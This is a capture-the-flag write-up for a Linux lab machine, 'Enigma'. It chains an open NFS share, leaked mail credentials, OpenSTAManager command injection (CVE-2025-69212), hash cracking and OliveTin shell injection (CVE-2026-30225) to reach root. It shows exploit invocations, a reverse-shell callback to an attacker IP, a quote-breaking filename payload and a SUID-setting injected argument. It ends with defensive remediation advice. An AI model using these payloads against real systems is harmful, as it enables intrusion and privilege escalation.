# Machine Information

<table>
<tr>
<td><strong>IP Address</strong></td>
<td>10.129.5.5</td>
</tr>
<tr>
<td><strong>Operating System</strong></td>
<td>Linux (Ubuntu)</td>
</tr>
<tr>
<td><strong>Hostname</strong></td>
<td>Enigma</td>
</tr>
<tr>
<td><strong>Domain</strong></td>
<td>-</td>
</tr>
<tr>
<td><strong>Release Date</strong></td>
<td>27 June, 2026</td>
</tr>
<tr>
<td><strong>Difficulty</strong></td>
<td>Easy</td>
</tr>
</table>

# Machine Description

Enigma is a Linux machine that chains an anonymously-mountable NFS share, a leaked webmail credential, an authenticated OS command injection in OpenSTAManager (CVE-2025-69212), a cracked bcrypt hash and, finally, a local privilege escalation through a misconfigured instance of OliveTin (CVE-2026-30225) running as root.

# Exploitation Summary

The attack chain involved:
1. Scanning the host and discovering an NFS share (`/srv/nfs/onboarding`) exported to any client.
2. Mounting the share and recovering onboarding credentials from a PDF document, which granted access to a webmail interface.
3. Reading an internal email that leaked admin credentials for an OpenSTAManager instance exposed on a subdomain.
4. Exploiting CVE-2025-69212, an OS command injection in OpenSTAManager's P7M file processing, to obtain a reverse shell as `www-data`.
5. Recovering database credentials from OpenSTAManager's configuration file and dumping a bcrypt password hash for the user `haris` from the application database.
6. Cracking the hash offline with John the Ripper and switching user to `haris` to read the user flag.
7. Discovering a local instance of OliveTin running as `root` on `127.0.0.1:1337`, pivoting to it via a Chisel local port forward.
8. Exploiting CVE-2026-30225 in combination with an unvalidated `password`-type argument to inject shell commands into a backup action, setting the SUID bit on `/bin/bash` and escalating to root.

# Detailed Walkthrough

## Road to User flag

### ***Phase 1: Initial Network Reconnaissance and Service Discovery***

I started by scanning the open ports on the target:

```
$ sudo nmap 10.129.5.5 -Pn -sV -sC  

...SNIP...
  
PORT     STATE SERVICE  VERSION  
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)  
| ssh-hostkey:    
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)  
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)  
80/tcp   open  http     nginx 1.24.0 (Ubuntu)  
|_http-title: Did not follow redirect to http://enigma.htb/  
|_http-server-header: nginx/1.24.0 (Ubuntu)  
110/tcp  open  pop3     Dovecot pop3d  
|_pop3-capabilities: SASL PIPELINING RESP-CODES TOP CAPA STLS AUTH-RESP-CODE UIDL  
|_ssl-date: TLS randomness does not represent time  
| ssl-cert: Subject: commonName=enigma  
| Subject Alternative Name: DNS:enigma  
| Not valid before: 2026-02-18T20:33:33  
|_Not valid after:  2036-02-16T20:33:33  
111/tcp  open  rpcbind  2-4 (RPC #100000)  
| rpcinfo:    
|   program version    port/proto  service  
|   100000  2,3,4        111/tcp   rpcbind  
|   100000  2,3,4        111/udp   rpcbind  
|   100000  3,4          111/tcp6  rpcbind  
|   100000  3,4          111/udp6  rpcbind  
|   100003  3,4         2049/tcp   nfs  
|   100003  3,4         2049/tcp6  nfs  
|   100005  1,2,3      47221/tcp   mountd  
|   100005  1,2,3      50343/tcp6  mountd  
|   100005  1,2,3      58945/udp6  mountd  
|   100005  1,2,3      60820/udp   mountd  
|   100021  1,3,4      38605/tcp   nlockmgr  
|   100021  1,3,4      40268/udp   nlockmgr  
|   100021  1,3,4      44825/tcp6  nlockmgr  
|   100021  1,3,4      49303/udp6  nlockmgr  
|   100024  1          33493/tcp6  status  
|   100024  1          49753/udp   status  
|   100024  1          56857/tcp   status  
|   100024  1          58244/udp6  status  
|   100227  3           2049/tcp   nfs_acl  
|_  100227  3           2049/tcp6  nfs_acl  
143/tcp  open  imap     Dovecot imapd (Ubuntu)  
|_imap-capabilities: capabilities have ID ENABLE IDLE STARTTLS SASL-IR LITERAL+ IMAP4rev1 more post-log  
in LOGINDISABLEDA0001 Pre-login OK listed LOGIN-REFERRALS  
|_ssl-date: TLS randomness does not represent time  
| ssl-cert: Subject: commonName=enigma  
| Subject Alternative Name: DNS:enigma  
| Not valid before: 2026-02-18T20:33:33  
|_Not valid after:  2036-02-16T20:33:33  
993/tcp  open  ssl/imap Dovecot imapd (Ubuntu)  
|_imap-capabilities: capabilities have ID ENABLE IDLE SASL-IR LITERAL+ IMAP4rev1 more post-login OK Pre  
-login AUTH=PLAINA0001 listed LOGIN-REFERRALS  
| ssl-cert: Subject: commonName=enigma  
| Subject Alternative Name: DNS:enigma  
| Not valid before: 2026-02-18T20:33:33  
|_Not valid after:  2036-02-16T20:33:33  
|_ssl-date: TLS randomness does not represent time  
995/tcp  open  ssl/pop3 Dovecot pop3d  
|_pop3-capabilities: SASL(PLAIN) USER RESP-CODES TOP CAPA PIPELINING AUTH-RESP-CODE UIDL  
| ssl-cert: Subject: commonName=enigma  
| Subject Alternative Name: DNS:enigma  
| Not valid before: 2026-02-18T20:33:33  
|_Not valid after:  2036-02-16T20:33:33  
|_ssl-date: TLS randomness does not represent time  
2049/tcp open  nfs_acl  3 (RPC #100227)  
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel  
  
...SNIP...
```

With the NFS service active, I immediately checked whether something was available to mount locally:

```
$ showmount -e enigma.htb
Export list for enigma.htb:
/srv/nfs/onboarding *
```

Given the presence of the `*` wildcard, every client is allowed to mount the share, so I mounted the directory locally right away:

```
$ mkdir mount && sudo mount -t nfs -o nolock 10.129.5.5:/srv/nfs/onboarding ~/HTB-machines/Easy/Linux/Active/Enigma/mount
```

Inside this directory there was a file named `New_Employee_Access.pdf`, which contained the credentials `kevin:Enigma2024!` for a vhost exposing the web interface of the mail service. 

![](Easy/Linux/Retired/Enigma/1.png)

Logging into the mailbox with these credentials, I was able to read an email sent by the user Sarah.

![](Easy/Linux/Retired/Enigma/2.png)

With the credentials `sarah:Enigma2024!` I accessed Sarah's mailbox, which contained an email with the credentials `admin:Ne3s4rtars78s` to access the OpenSTAManager dashboard exposed on the subdomain `support_001.enigma.htb`.

![](Easy/Linux/Retired/Enigma/3.png)

![](Easy/Linux/Retired/Enigma/4.png)

### ***Phase 2: Authenticated RCE via OpenSTAManager (CVE-2025-69212)***

The OpenSTAManager version in use was 2.8, affected by the vulnerability CVE-2025-69212, a critical OS Command Injection vulnerability (CWE-78, CVSS 4.0: 9.4) in the `decodeP7M()` function located in `src/Util/XML.php`. This function is reachable through the `importFE_ZIP` plugin, used to import electronic invoices delivered as signed P7M files packed inside a ZIP archive. The vulnerable code looks roughly like this:

```php
// src/Util/XML.php:100
public static function decodeP7M($file)
{
    $directory = pathinfo($file, PATHINFO_DIRNAME);
    $output_file = $directory.'/'.basename($file, '.p7m');

    exec('openssl smime -verify -noverify -in "'.$file.'" -inform DER -out "'.$output_file.'"', $output, $cmd);
}
```

The `$file` parameter comes directly from the filename of the `.p7m` entry extracted from the uploaded ZIP archive. The filename is wrapped in double quotes but never passed through `escapeshellarg()`, so an attacker who controls the archive's filenames can break out of the quoted string and inject arbitrary shell commands, which are then executed by `exec()` with the privileges of the web server. Since `ZipArchive::extractTo()` treats `/` as a path separator, the injected filename cannot contain `/` directly; the public PoC gets around this by base64-encoding the actual payload and piping it through `base64 -d | bash` in the background, so the inner payload can freely use paths such as `/dev/tcp/<ip>/<port>` without breaking the ZIP structure. Exploitation requires valid application credentials with access to the invoice import feature, which in this case were the leaked `admin` credentials. I first started a listener on my machine:

```
$ nc -lvnp 8888
listening on [any] 8888 ...
```

I then ran the exploit (based on the public PoC [CVE-2025-69212-PoC](https://github.com/BridgerAlderson/CVE-2025-69212-PoC)):

```
$ python3 ./exploit.py -t http://support_001.enigma.htb -u admin -p Ne3s4rtars78s --reverse-shell 10.10.14.86 8888    
  
 _______      ________    ___   ___ ___  _____         __ ___ ___  __ ___  
/ ____\ \    / /  ____|  |__ \ / _ \__ \| ____|       / // _ \__ \/_ |__ \  
| |     \ \  / /| |__ ______ ) | | | | ) | |__ ______ / /| (_) | ) || |  ) |  
| |      \ \/ / |  __|______/ /| | | |/ /|___ \______| '_ \__, |/ / | | / /  
| |____   \  /  | |____    / /_| |_| / /_ ___) |     | (_) |/ // /_ | |/ /_  
\_____|   \/   |______|  |____|\___/____|____/       \___//_/|____||_|____|  
  
   OpenSTAManager <= 2.9.8  |  OS Command Injection  
   P7M File Processing — decodeP7M() exec() sink  
  
 CVE-2025-69212 Proof of Concept  
  
 ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━  
 [*] Authenticating as admin...  
 [+] Authenticated successfully.  
 ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━  
  
 ══════════════════════════════════════════════════════════════  
 ║ PLUGIN DETECTION  
 ══════════════════════════════════════════════════════════════  
 [*] Scanning for P7M vulnerable plugin...  
 [*] Found 84 module(s).  
 [+] Found 2 candidate(s).  
 ├─ Module ID: 14  
 ├─ Plugin ID: 21  
 └─ Upload endpoint: save → http://support_001.enigma.htb/actions.php  
 ══════════════════════════════════════════════════════════════  
  
  
 ══════════════════════════════════════════════════════════════  
 ║ REVERSE SHELL  
 ══════════════════════════════════════════════════════════════  
 ├─ Method: bash  
 └─ Target: 10.10.14.86:8888  
  
 [!] Start listener: nc -lvnp 8888  
  
 [?] Press Enter when ready...  
 [*] Delivering payload...  
 [*] Switched to working module: 15/19  
 [+] Payload delivered!  
 ══════════════════════════════════════════════════════════════  
  
  
 ─── Stats: 88 requests in 51.5s ───
```

**The exploit chain, in short:** the script first authenticates to OpenSTAManager as `admin` and enumerates the installed modules/plugins to locate the one exposing the `importFE_ZIP` upload endpoint (`actions.php`). It then builds a ZIP archive containing a `.p7m` file whose name is crafted to break out of the double-quoted string in the `exec()` call (e.g. `invoice.p7m";INJECTED_COMMAND;echo ".p7m`), wraps the actual reverse-shell one-liner in base64 to avoid forbidden `/` characters, and uploads the archive through the `save` action. When OpenSTAManager extracts the ZIP and processes the `.p7m` file through `decodeP7M()`, the injected command is executed by the underlying shell, which in this case triggers a bash reverse shell back to the attacker's listener. The exploit was successful, returning a reverse shell in the context of the `www-data` service account:

```
connect to [10.10.14.86] from (UNKNOWN) [10.129.5.5] 58334  
bash: cannot set terminal process group (1531): Inappropriate ioctl for device  
bash: no job control in this shell  
www-data@enigma:~/html/openstamanager$ id  
id  
uid=33(www-data) gid=33(www-data) groups=33(www-data)  
www-data@enigma:~/html/openstamanager$
```

I first stabilized the reverse shell into an interactive one:

```
www-data@enigma:~/html/openstamanager$ python3 -c 'import pty; pty.spawn("/bin/bash")'  
<er$ python3 -c 'import pty; pty.spawn("/bin/bash")'  
www-data@enigma:~/html/openstamanager$ ^Z  
[1]+  Stopped                    nc -lvnp 8888  
  
┌──(yus3r㉿kali)-[~/Tools]  
└─$ stty raw -echo; fg  
nc -lvnp 8888  
  
www-data@enigma:~/html/openstamanager$
```

Inside the file `config.inc.php` there were credentials to access the internal database service:

```
www-data@enigma:~/html/openstamanager$ cat config.inc.php  
<?php  
  
...SNIP...
  
// Impostazioni di base per l'accesso al database  
$db_host = 'localhost';  
$db_username = 'brollin';  
$db_password = 'Fri3nds@9099';  
$db_name = 'openstamanager';  
// $port = '|port|';  
$db_options = [  
   // 'sort_buffer_size' => '2M',  
];  
  
...SNIP...  
```

Using the credentials `brollin:Fri3nds@9099` I logged into the MySQL service:

```
www-data@enigma:~/html/openstamanager$ mysql -u brollin -p'Fri3nds@9099'  

...SNIP...  
  
mysql>
```

I enumerated the existing databases and selected `openstamanager`:

```
mysql> show databases;  
+--------------------+  
| Database           |  
+--------------------+  
| information_schema |  
| openstamanager     |  
| performance_schema |  
+--------------------+  
3 rows in set (0.00 sec) 
```

```
mysql> use openstamanager;
```

The `zz_users` table contained the encrypted password of the user haris:

``` 
mysql> select * from zz_users;  

...SNIP...

|  2 | haris | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC | haris@enigma.htb |  1 | 5 | 1 | 2026-02-18 20:58:28 | 2026-05-26 11:07:03 | NULL | NULL | |  

...SNIP...
```

The password was hashed with bcrypt, so I passed the correct format to John the Ripper for cracking:

```
$ john --format=bcrypt --wordlist=/home/yus3r/Tools/SecLists/Passwords/rockyou.txt haris.hash  

...SNIP...
 
bestfriends      (?)        

...SNIP...
```

The credentials `haris:bestfriends` did not work over SSH, so I tried switching user directly from the reverse shell, and it worked:

```
www-data@enigma:~/html/openstamanager$ su haris  
Password:    
haris@enigma:/var/www/html/openstamanager$
```

Once logged in as `haris`, I retrieved the user flag:

```
haris@enigma:~$ cat /home/haris/user.txt  
```

<mark>User flag</mark>: `1fc6fa9f640cafaf78eb15f656838260`
## Road to Root flag

##### ***Phase 1: Discovering OliveTin***

Inside the `/opt` directory there was the OliveTin directory:

```
haris@enigma:/opt$ ls -la  
total 16  
drwxr-xr-x  3 root root 4096 Jun 23 14:14 .  
drwxr-xr-x 23 root root 4096 Jun 23 14:14 ..  
drwxr-xr-x  3 root root 4096 Jun 23 14:14 OliveTin  
-rw-r--r--  1 root root  436 May 26  2026 roundcube
```

OliveTin is a lightweight, self-hosted web interface that exposes a set of predefined shell commands as clickable "actions" in a browser, so that non-technical users, tablets, or automation dashboards can trigger commands without needing SSH access. Each action is defined in a YAML configuration file as a shell template with optional arguments, and the OliveTin daemon simply runs the corresponding command on the host when the action is triggered from the web UI or its API, under whatever user the OliveTin process itself runs as. I checked the service version:

```
haris@enigma:/opt/OliveTin/OliveTin-linux-amd64$ /usr/local/bin/OliveTin --version  
INFO OliveTin is just printing the startup message  commit="d22bdeb" date="2026-02-14T20:41:10Z" version="3000.10.0"
```

Version 3000.10.0 is affected by the vulnerability CVE-2026-30225, an authentication-context confusion bug in OliveTin's `RestartAction` handler. When an action is restarted, it rebuilds the internal request without the caller's authentication headers/cookies, so the request resolves as `guest`. If `guest` has broader ACL permissions than the original caller, this lets a low-privileged user bypass ACLs. Fixed in 3000.11.1. On builds ≤ 3000.10.x, the handler is effectively a no-op (empty `BindingId`, fails with `action with ID "" not found`), so `RestartAction` itself was not exploitable here. The real impact came from the permissive defaults still present in the running `config.yaml`:

```yaml
authRequireGuestsToLogin: false
...
defaultPermissions:
  view: true
  exec: true
  logs: true
...
accessControlLists:
  - name: admin_acl
    matchUsergroups: ["admins"]
    ...
```

With `authRequireGuestsToLogin: false`, any unauthenticated caller resolves as `guest` and inherits `defaultPermissions`, which grant `exec: true` globally, so a guest can trigger any action via `StartActionAndWait` without logging in. The only stricter policy, `admin_acl`, only applies to the `admins` group; since `authLocalUsers.users` is commented out, no account belongs to it, so it never actually applies and the permissive defaults govern everything. This matches the web UI: the dashboard at `http://127.0.0.1:1337` is fully interactive before any login (note the "Login" link still shown top-right), with every configured action, including Backup Database, rendered as a clickable tile for the unauthenticated `guest` session. Since actions run as the OliveTin process user, and OliveTin ran as `root` here, triggering Backup Database from this guest-reachable dashboard leads to arbitrary command execution as `root`, by supplying a crafted argument value that breaks out of the underlying shell command (the technique used by the public [CVE-2026-30225-OliveTin-RCE](https://github.com/hackerking24/CVE-2026-30225-OliveTin-RCE) PoC, built specifically against this box). I confirmed that OliveTin's port 1337 was open:

```
www-data@enigma:~/html/openstamanager$ netstat -antp

...SNIP...

tcp        0      0 127.0.0.1:1337          0.0.0.0:*               LISTEN      -

...SNIP...
```

Finally, I checked under which user context the process was running, and it was indeed `root`:

```  
haris@enigma:/opt/OliveTin/OliveTin-linux-amd64$ ps aux | grep 'OliveTin'  
root        1512  0.0  0.3 1238736 14940 ?       Ssl  17:25   0:00 /usr/local/bin/OliveTin  
haris       3726  0.0  0.0   7032  2416 pts/0    S+   21:25   0:00 grep --color=auto OliveTin
```

Since the service was only listening on localhost, and therefore not directly reachable from my machine, I performed Local Port Forwarding with Chisel. After transferring it, I started the Chisel server on the target machine:

```
haris@enigma:~$ ./chisel server -p 1234  
2026/12/18 10:06:44 server: Fingerprint D6OeeYTBjfXQ9H/QL3/AdeuhWsOG6PM6LauewWC/wqY=  
2026/12/18 10:06:44 server: Listening on http://0.0.0.0:1234
```

I then established the connection to the Chisel server and exposed the internal port 1337, allowing me to reach OliveTin's web interface:

```
$ ./chisel client 10.129.5.78:1234 3333:127.0.0.1:1337
```

![](Easy/Linux/Retired/Enigma/5.png)

##### ***Phase 2: Exploiting CVE-2026-30225 for root***

Now that the service was reachable, I ran the exploit. 

```
$ python3 ./CVE-2026-30225_exploit.py -u http://127.0.0.1:3333 exploit --action backup_database --set db_user=root --set db_name=x --inject db_pass --quote single --cmd 'chmod u+s /bin/bash'  
[*] as guest: StartActionAndWait actionId='backup_database'  
[*] arguments: [{"name": "db_user", "value": "root"}, {"name": "db_name", "value": "x"}, {"name": "db_  
pass", "value": "x'; chmod u+s /bin/bash; echo __OT_DONE__ #"}]  
[+] exitCode=0  ranAs='guest'  trackingId=f2c9a3ca-714f-4d3d-8511-25ae5c635fec  
----------------------------------------------------------------  
mysqldump: [Warning] Using a password on the command line interface can be insecure.  
Usage: mysqldump [OPTIONS] database [tables]  
OR     mysqldump [OPTIONS] --databases [OPTIONS] DB1 [DB2 DB3...]  
OR     mysqldump [OPTIONS] --all-databases [OPTIONS]  
For more options, use mysqldump --help  
__OT_DONE__
```

This PoC script first authenticates (or simply connects as `guest`, since no login is required) and can enumerate the available actions, flagging which ones accept argument types that are not validated server-side. In this case, the `backup_database` action accepts a `db_pass` argument of type `password`, which sits unescaped inside single quotes in the underlying `mysqldump` shell command. The script sets `db_user=root` and `db_name=x` as harmless values, and injects the `db_pass` argument with a payload that closes the quote, chains the desired command, and comments out the rest of the line, then calls `StartActionAndWait` so the action is executed immediately as the OliveTin process user (`root`). The injected command in this case sets the SUID bit on `/bin/bash`, which gives a straightforward and persistent path to a root shell. I verified that it was successful by checking the presence of the SUID bit on the `/bin/bash` binary:

```
haris@enigma:~$ ls -l /bin/bash  
-rwsr-xr-x 1 root root 1446024 Mar 31  2024 /bin/bash  
```

Finally, I launched bash in privileged mode and retrieved the root flag:

```
haris@enigma:~$ /bin/bash -p  
bash-5.2# id  
uid=1000(haris) gid=1000(haris) euid=0(root) groups=1000(haris),100(users)  
bash-5.2# cat /root/root.txt  
75d788c455afeae3d064586ae1861246
```

# Key Vulnerabilities Exploited

- **Unauthenticated NFS share**: the `/srv/nfs/onboarding` export was reachable by any client (`*` wildcard), leaking an onboarding PDF with valid webmail credentials.
- **Credential reuse / information disclosure via email**: an internal email left OpenSTAManager admin credentials exposed to anyone with mailbox access.
- **CVE-2025-69212**: an authenticated OS command injection in OpenSTAManager's P7M decoding routine, allowing arbitrary command execution as `www-data` through a crafted ZIP/P7M filename.
- **Plaintext/hardcoded database credentials**: the OpenSTAManager configuration file stored the MySQL credentials in clear text, enabling direct database access.
- **Weak password policy**: the bcrypt hash of user `haris` was crackable with a standard wordlist (`rockyou.txt`).
- **CVE-2026-30225 + insecure OliveTin defaults**: OliveTin ran as `root` with guest execution enabled and an action exposing an unvalidated `password`-type argument, allowing shell injection and full privilege escalation.

# Conclusion

Enigma demonstrates a realistic, multi-stage attack chain where several individually "minor" misconfigurations compound into full compromise: an overly permissive NFS export leaks initial credentials, those credentials cascade through a webmail account into an outdated OpenSTAManager instance vulnerable to an authenticated command injection (CVE-2025-69212), and poor secrets handling and weak password choices allow lateral movement to a second user. Privilege escalation is then achieved by abusing a locally-exposed, root-owned OliveTin instance affected by CVE-2026-30225, combined with an unvalidated action argument that enables shell injection. The box is a good reminder of the cumulative risk posed by exported shares with no access control, credentials stored or transmitted in clear text, reused/weak passwords, and automation tools (like OliveTin) running with excessive privileges and permissive default configurations. From a defensive standpoint, most of this chain could have been broken at any single link: restricting the NFS export to specific trusted hosts instead of `*`, never storing plaintext credentials in documents or application config files, enforcing stronger password policies, and promptly patching OpenSTAManager and OliveTin to their fixed versions (≥ the releases addressing CVE-2025-69212 and CVE-2026-30225 respectively) would each have stopped the attack at an earlier stage. On the OliveTin side specifically, setting `authRequireGuestsToLogin: true`, removing `exec` from `defaultPermissions`, and — critically — never running the service as `root` would have neutralized the final privilege escalation even without patching the CVE itself.
